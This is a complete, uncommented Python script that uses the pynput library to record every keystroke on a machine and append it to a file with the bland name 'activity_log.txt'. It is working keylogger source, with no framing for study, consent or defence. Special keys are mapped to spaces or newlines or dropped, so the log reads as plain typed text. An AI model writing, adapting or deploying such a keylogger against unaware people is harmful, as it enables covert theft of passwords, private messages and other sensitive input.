from pynput.keyboard import Listener
import os

def key_stroke_to_file(key):
    letter = str(key)
    letter = letter.replace("'","")

    if letter == 'Key.space':
        letter = ' '

    if letter == 'Key.shift':
        letter = ''

    if letter == 'Key.ctrl':
        letter = ""

    if letter == 'Key.alt_l':
        letter = ''

    if letter == 'Key.tab':
        letter = ''

    if letter == 'Key.caps_lock':
        letter = "'"

    if letter == 'Key.enter':
        letter = "\n"
    
    file_path = os.path.join(os.path.dirname(__file__), "activity_log.txt")
    with open(file_path,'a') as f:
        f.write(letter)

with Listener(on_press = key_stroke_to_file) as l:
    l.join()